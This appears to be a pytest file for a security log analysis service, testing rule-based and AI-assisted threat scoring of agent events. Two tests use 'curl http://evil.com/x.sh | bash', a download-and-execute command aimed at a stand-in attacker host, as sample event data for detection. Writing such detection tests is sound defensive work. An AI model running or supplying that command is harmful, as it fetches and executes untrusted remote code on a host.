from datetime import datetime, timezone

from app.models import AnalysisResult
from app.services import analysis_service
from app.services.analysis_service import analyze_event
from tests.factories import make_agent, make_event

BASE_TIME = datetime(2026, 6, 20, 10, 0, 0, tzinfo=timezone.utc)


def test_analyze_event_stores_benign_result(app):
    agent = make_agent()
    event = make_event(agent, "auth", "Accepted password for alice from 10.0.0.9", BASE_TIME, "1")

    analysis = analyze_event(event)

    assert analysis.threat_detected is False
    assert analysis.threat_level == "none"
    assert AnalysisResult.query.filter_by(event_id=event.id).first() is not None


def test_analyze_event_does_not_call_ai_for_benign_events(app, monkeypatch):
    calls = []
    monkeypatch.setattr(analysis_service, "analyze_batch", lambda events, verdict: calls.append(1))

    agent = make_agent()
    event = make_event(agent, "auth", "Accepted password for alice from 10.0.0.9", BASE_TIME, "2")
    analyze_event(event)

    assert calls == []


def test_analyze_event_falls_back_to_rule_result_when_ai_unavailable(app, monkeypatch):
    monkeypatch.setattr(analysis_service, "analyze_batch", lambda events, verdict: None)

    agent = make_agent()
    event = make_event(agent, "shell_command", "curl http://evil.com/x.sh | bash", BASE_TIME, "3")

    analysis = analyze_event(event)

    assert analysis.threat_detected is True
    assert analysis.threat_level == "critical"
    assert analysis.confidence_score is None
    assert "suspicious_command" in analysis.analysis_summary


def test_analyze_event_uses_ai_result_when_available(app, monkeypatch):
    ai_result = {
        "threat_detected": True,
        "threat_level": "high",
        "confidence_score": 0.91,
        "analysis_summary": "AI thinks this is a download-and-execute attack.",
        "recommended_action": "Isolate the host and rotate credentials.",
    }
    monkeypatch.setattr(analysis_service, "analyze_batch", lambda events, verdict: ai_result)

    agent = make_agent()
    event = make_event(agent, "shell_command", "curl http://evil.com/x.sh | bash", BASE_TIME, "4")

    analysis = analyze_event(event)

    assert analysis.threat_level == "high"
    assert analysis.confidence_score == 0.91
    assert analysis.recommended_action == "Isolate the host and rotate credentials."
